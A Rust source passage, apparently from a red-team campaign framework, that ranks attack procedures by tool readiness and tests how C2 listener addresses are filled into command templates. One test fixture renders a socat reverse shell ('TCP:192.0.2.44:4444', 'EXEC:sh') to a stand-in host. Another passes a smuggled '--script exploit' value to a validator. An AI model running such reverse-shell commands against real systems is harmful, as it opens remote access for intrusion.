    if procedure.run_on_target == Some(false) && exec_system_id.is_none() {
        return ProcedureReadiness::Unknown;
    }

    let system_id = exec_system_id.unwrap_or(target_id);
    let Some(sys_ref) = campaign.get_system_entity(system_id) else {
        return ProcedureReadiness::Unknown;
    };
    procedure_readiness_on_system(procedure, &ttp.tactic, sys_ref.entity().system())
}

/// Return the best runnable procedure, preferring a confirmed-ready procedure
/// over one whose tool availability is still unknown. Armory order breaks ties.
pub fn recommended_procedure<'a>(
    ttp: &'a armory::Ttp,
    campaign: &Campaign,
    target_id: &str,
    exec_system_id: Option<&str>,
) -> Option<&'a Procedure> {
    if duplicate_procedure_id(ttp).is_some() {
        return None;
    }
    let planner = ClientExecutionPlanner::new(campaign);
    let states = ttp
        .procedures
        .iter()
        .map(|procedure| {
            let readiness =
                if ProcedureExecutionSemantics::from_definition(procedure).needs_client_plan() {
                    planner
                        .plan(ttp, procedure, target_id, None, exec_system_id)
                        .map(|plan| plan.readiness)
                        .unwrap_or(ProcedureReadiness::Unavailable)
                } else {
                    procedure_readiness(ttp, procedure, campaign, target_id, exec_system_id)
                };
            (procedure, readiness)
        })
        .collect::<Vec<_>>();
    [ProcedureReadiness::Ready, ProcedureReadiness::Unknown]
        .into_iter()
        .find_map(|wanted| {
            states
                .iter()
                .find(|(_, readiness)| *readiness == wanted)
                .map(|(procedure, _)| *procedure)
        })
}

/// Best-case tool readiness for a TTP against `target_id`, i.e. the readiness of
/// the most-runnable procedure (the runtime falls back to whichever procedure
/// can run). Client tool evidence comes from the executor, not the addressed
/// resource. Missing channel evidence does not contradict tool availability.
///
/// Shared by the applicability gate ([`ttp_tool_satisfied`](crate::ttp_applicability::ttp_tool_satisfied),
/// which treats `> 0.0` as runnable) and the `reliability` consideration (which
/// uses the value to prefer confirmed-runnable actions) so the two never drift.
pub fn best_tool_readiness(ttp: &armory::Ttp, campaign: &Campaign, target_id: &str) -> f32 {
    best_tool_readiness_with_context(
        ttp,
        campaign,
        target_id,
        &ClientExecutionPlanner::new(campaign),
    )
}

pub(crate) fn best_tool_readiness_with_context(
    ttp: &armory::Ttp,
    campaign: &Campaign,
    target_id: &str,
    planner: &ClientExecutionPlanner<'_>,
) -> f32 {
    if ttp.procedures.is_empty() {
        return 1.0;
    }
    ttp.procedures
        .iter()
        .map(|procedure| {
            let readiness =
                if ProcedureExecutionSemantics::from_definition(procedure).needs_client_plan() {
                    match planner.plan(ttp, procedure, target_id, None, None) {
                        Ok(plan) => plan.readiness,
                        // Tool confidence and channel availability are independent.
                        // Without a binding there is no contradictory tool evidence.
                        Err(ExecuteActionError::NoExecChannel(_)) => ProcedureReadiness::Unknown,
                        Err(_) => ProcedureReadiness::Unavailable,
                    }
                } else {
                    procedure_readiness(ttp, procedure, campaign, target_id, None)
                };
            match readiness {
                ProcedureReadiness::Ready => 1.0,
                ProcedureReadiness::Unknown => UNKNOWN_TOOL_READINESS,
                ProcedureReadiness::Unavailable => 0.0,
            }
        })
        .fold(0.0_f32, f32::max)
}

/// Resolve the first word of `cmd` using a system's binary map.
///
/// If the first word of `cmd` is a known binary with a `Present` path that
/// differs from the bare name (e.g. `kubectl` → `/tmp/kubectl`), the first
/// occurrence of the bare name is replaced with the resolved path.
///
/// Words that already contain `/` are skipped - they are already absolute
/// paths and do not need further resolution.
///
fn ground_binary_in_cmd(
    cmd: &str,
    binaries: &std::collections::HashMap<String, ran_domain::BinaryPresence>,
) -> String {
    use ran_domain::BinaryPresence;

    let first_word = match cmd.split_whitespace().next() {
        Some(w) => w,
        None => return cmd.to_string(),
    };

    // Already an absolute/relative path - nothing to resolve.
    if first_word.contains('/') {
        return cmd.to_string();
    }

    if let Some(BinaryPresence::Present(path)) = binaries.get(first_word) {
        if !path.is_empty() && path.as_str() != first_word {
            // Replace the first occurrence of `first_word` in `cmd`, which is
            // guaranteed to be at a word boundary since it is the first token.
            if let Some(pos) = cmd.find(first_word) {
                let mut result = cmd.to_string();
                result.replace_range(pos..pos + first_word.len(), path.as_str());
                return result;
            }
        }
    }

    cmd.to_string()
}

#[cfg(test)]
mod listener_grounding_tests {
    use std::collections::HashMap;

    use armory::{Procedure, Ttp, TtpParam};
    use c2::BUILTIN_C2_ID;
    use ran_domain::{Entity, EntityId, HostsListener, Listener};

    use super::{ground_listener_defaults, normalize_string_list_params, Campaign};
    use crate::campaign::ExecuteActionError;
    use crate::effects::ground_template;
    use crate::InitialKnowledge;

    fn listener_ttp() -> Ttp {
        Ttp {
            params: vec![TtpParam {
                name: "LISTENER_REF".to_string(),
                param_type: "Listener".to_string(),
                description: String::new(),
                required: true,
                default: String::new(),
                options: vec![],
            }],
            procedures: vec![Procedure::new(
                "shell",
                "connect ${LISTENER} ${LISTENER_PORT}",
            )],
            ..Ttp::new("reverse-shell", "Reverse shell", "Execution")
        }
    }

    fn campaign_with_listener(port: u16) -> (Campaign, Listener) {
        let mut campaign = Campaign::bootstrap_with_knowledge(
            "Ran",
            InitialKnowledge {
                clusters: vec![],
                operator_host_ips: vec!["192.0.2.44".parse().unwrap()],
                ..Default::default()
            },
        );
        let listener = Listener::new(port, "tcp");
        campaign.insert_entity(&listener);
        campaign.insert_relation(&HostsListener::new(
            BUILTIN_C2_ID,
            listener.entity_id().0.clone(),
        ));
        (campaign, listener)
    }

    #[test]
    fn selected_listener_grounds_reachable_host_and_numeric_port() {
        let (campaign, listener) = campaign_with_listener(4444);
        let ttp = listener_ttp();
        let mut args = HashMap::from([
            ("LISTENER_REF".to_string(), listener.entity_id().0),
            ("LISTENER".to_string(), "${LISTENER}".to_string()),
            ("LISTENER_PORT".to_string(), "${LISTENER_PORT}".to_string()),
        ]);

        ground_listener_defaults(&ttp, &mut args, &campaign).unwrap();

        assert_eq!(args["LISTENER"], "192.0.2.44");
        assert_eq!(args["LISTENER_PORT"], "4444");
        let rendered = ground_template(&ttp.procedures[0].command, &args);
        assert!(!rendered.contains("${LISTENER}"));
        assert!(!rendered.contains("${LISTENER_PORT}"));
    }

    #[test]
    fn explicit_listener_host_and_port_are_preserved_without_a_selection() {
        let (campaign, _) = campaign_with_listener(4444);
        let ttp = listener_ttp();
        let mut args = HashMap::from([
            ("LISTENER".to_string(), "callback.example.test".to_string()),
            ("LISTENER_PORT".to_string(), "8443".to_string()),
        ]);

        ground_listener_defaults(&ttp, &mut args, &campaign).unwrap();

        assert_eq!(args["LISTENER"], "callback.example.test");
        assert_eq!(args["LISTENER_PORT"], "8443");
    }

    #[test]
    fn missing_listener_selection_fails_even_when_multiple_listeners_are_active() {
        let (mut campaign, _) = campaign_with_listener(4444);
        let other = Listener::new(5555, "tcp");
        campaign.insert_entity(&other);
        campaign.insert_relation(&HostsListener::new(
            BUILTIN_C2_ID,
            other.entity_id().0.clone(),
        ));
        let ttp = listener_ttp();
        let mut args = HashMap::from([
            ("LISTENER".to_string(), "${LISTENER}".to_string()),
            ("LISTENER_PORT".to_string(), "${LISTENER_PORT}".to_string()),
        ]);

        let error = ground_listener_defaults(&ttp, &mut args, &campaign).unwrap_err();

        assert!(matches!(
            error,
            ExecuteActionError::InvalidInput(reason) if reason.contains("Listener selection")
        ));
        assert_eq!(args["LISTENER"], "${LISTENER}");
        assert_eq!(args["LISTENER_PORT"], "${LISTENER_PORT}");
    }

    #[test]
    fn listener_selection_must_name_an_active_listener_entity() {
        let (campaign, _) = campaign_with_listener(4444);
        let ttp = listener_ttp();
        let mut args = HashMap::from([
            ("LISTENER_REF".to_string(), "listener/tcp/5555".to_string()),
            ("LISTENER".to_string(), "${LISTENER}".to_string()),
        ]);

        let error = ground_listener_defaults(&ttp, &mut args, &campaign).unwrap_err();

        assert!(matches!(
            error,
            ExecuteActionError::InvalidInput(reason) if reason.contains("active Listener entity")
        ));
        assert_eq!(
            EntityId::new("listener/tcp/4444").0,
            "listener/tcp/4444",
            "canonical IDs remain protocol/port based"
        );
    }

    #[test]
    fn listener_tokens_in_json_string_list_defaults_are_grounded() {
        let (campaign, listener) = campaign_with_listener(4444);
        let mut ttp = listener_ttp();
        ttp.params.extend([
            TtpParam {
                name: "LISTENER".to_string(),
                param_type: "string".to_string(),
                description: String::new(),
                required: false,
                default: "${LISTENER}".to_string(),
                options: vec![],
            },
            TtpParam {
                name: "LISTENER_PORT".to_string(),
                param_type: "int".to_string(),
                description: String::new(),
                required: false,
                default: "${LISTENER_PORT}".to_string(),
                options: vec![],
            },
            TtpParam {
                name: "Arguments".to_string(),
                param_type: "stringList".to_string(),
                description: String::new(),
                required: false,
                default: "[\"TCP:${LISTENER}:${LISTENER_PORT}\", \"EXEC:sh\"]".to_string(),
                options: vec![],
            },
        ]);
        ttp.procedures[0].command = "socat {{ Arguments | json_encode }}".to_string();
        let mut args = HashMap::from([
            ("LISTENER_REF".to_string(), listener.entity_id().0),
            ("LISTENER".to_string(), "${LISTENER}".to_string()),
            ("LISTENER_PORT".to_string(), "${LISTENER_PORT}".to_string()),
            (
                "Arguments".to_string(),
                "[\"TCP:${LISTENER}:${LISTENER_PORT}\",\"EXEC:sh\"]".to_string(),
            ),
        ]);

        ground_listener_defaults(&ttp, &mut args, &campaign).unwrap();
        normalize_string_list_params(&ttp, &mut args).unwrap();
        let rendered = ground_template(&ttp.procedures[0].command, &args);

        assert_eq!(args["Arguments"], "[\"TCP:192.0.2.44:4444\",\"EXEC:sh\"]");
        assert!(!rendered.contains("${LISTENER}"));
        assert!(!rendered.contains("${LISTENER_PORT}"));
    }
}

#[cfg(test)]
mod k8s_auth_tests {
    use super::{
        normalize_string_list_params, validate_option_params, ExecuteActionError, ResolvedK8sAuth,
    };
    use armory::{Ttp, TtpParam};
    use std::collections::HashMap;

    #[test]
    fn kubeconfig_auth_grounds_context_flag() {
        let auth = ResolvedK8sAuth::Kubeconfig {
            id: "k8s/credential/staging".to_string(),
            context: Some("staging".to_string()),
        };
        assert_eq!(
            auth.kubectl_arg(false),
            "--kubeconfig \"$KUBECONFIG\" --context staging"
        );
    }

    #[test]
    fn kubeconfig_auth_without_context_omits_flag() {
        let auth = ResolvedK8sAuth::Kubeconfig {
            id: "k8s/credential/prod".to_string(),
            context: None,
        };
        assert_eq!(auth.kubectl_arg(false), "--kubeconfig \"$KUBECONFIG\"");
    }

    #[test]
    fn string_list_parameters_are_normalized_as_json_arrays() {
        let ttp = Ttp {
            params: vec![TtpParam {
                name: "Arguments".to_string(),
                param_type: "stringList".to_string(),
                description: String::new(),
                required: false,
                default: "[]".to_string(),
                options: vec![],
            }],
            ..Ttp::new("test", "Test", "Execution")
        };
        let mut args = HashMap::from([("Arguments".to_string(), r#"["one","two"]"#.to_string())]);

        normalize_string_list_params(&ttp, &mut args).expect("valid list");
        assert_eq!(args["Arguments"], r#"["one","two"]"#);

        args.insert("Arguments".to_string(), "not a list".to_string());
        assert!(normalize_string_list_params(&ttp, &mut args).is_err());
    }

    #[test]
    fn option_parameters_reject_values_outside_the_declared_choices() {
        let ttp = Ttp {
            params: vec![TtpParam {
                name: "SCAN_TYPE".to_string(),
                param_type: "string".to_string(),
                description: String::new(),
                required: true,
                default: "sT".to_string(),
                options: vec!["sT".to_string(), "sV".to_string()],
            }],
            ..Ttp::new("test", "Test", "Discovery")
        };
        let valid = HashMap::from([("SCAN_TYPE".to_string(), "sV".to_string())]);
        let invalid = HashMap::from([("SCAN_TYPE".to_string(), "--script exploit".to_string())]);

        validate_option_params(&ttp, &valid).expect("declared option is valid");
        let error = validate_option_params(&ttp, &invalid).unwrap_err();
        assert!(matches!(
            error,
            ExecuteActionError::InvalidInput(reason) if reason.contains("must be one of: sT, sV")
        ));
    }

    #[test]
    fn option_list_parameters_validate_each_selected_choice() {
        let ttp = Ttp {
            params: vec![TtpParam {
                name: "SCAN_TYPES".to_string(),
                param_type: "stringList".to_string(),
                description: String::new(),
                required: true,
                default: r#"["sT"]"#.to_string(),
                options: vec!["sT".to_string(), "sV".to_string()],
            }],
            ..Ttp::new("test", "Test", "Discovery")
        };
        let valid = HashMap::from([("SCAN_TYPES".to_string(), r#"["sT","sV"]"#.to_string())]);
        let invalid = HashMap::from([("SCAN_TYPES".to_string(), r#"["sT","sS"]"#.to_string())]);

        validate_option_params(&ttp, &valid).expect("declared options are valid");
        assert!(validate_option_params(&ttp, &invalid).is_err());
    }
}
